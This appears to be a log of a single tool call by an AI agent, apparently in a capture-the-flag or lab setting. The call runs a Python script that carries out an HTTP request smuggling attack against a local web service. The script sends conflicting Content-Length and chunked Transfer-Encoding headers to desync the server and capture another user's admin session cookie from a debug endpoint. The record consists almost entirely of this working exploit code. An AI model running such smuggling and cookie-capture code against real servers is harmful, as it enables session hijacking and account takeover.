# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, time, re\n\nCOOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'\n\ndef smug(inner, follow, outer_path='/'):\n    body=('0\\r\\n\\r\\n'+inner).encode()\n    data=(f'POST {outer_path} HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session={COOKIE}\\r\\nContent-Length: {len(body)}\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n').encode()+body\n    s=socket.create_connection(('127.0.0.1',32862),timeout=5)\n    s.sendall(data); time.sleep(0.8)\n    s.sendall(follow.encode())\n    s.settimeout(4); buf=b''\n    try:\n        while True:\n            c=s.recv(4096)\n            if not c: break\n            buf+=c\n    except socket.timeout: pass\n    s.close()\n    return buf\n\n# capture: smuggle /wifi_settings?debug=session; victim (follow) is GET / -\u003e should return admin session cookie\nbuf=smug('GET /wifi_settings?debug=session HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nConnection: keep-alive\\r\\n\\r\\n','GET / HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\n\\r\\n')\nopen('/tmp/hrs_cap2.bin','wb').write(buf)\nfor m in re.finditer(rb'Set-Cookie: session=([^;\\r\\n]+)', buf):\n    print('SETCOOKIE', m.group(1))\nprint('LEN', len(buf))\nEOF"},"identifier":"smuggle_capture_victim_cookie"}
```

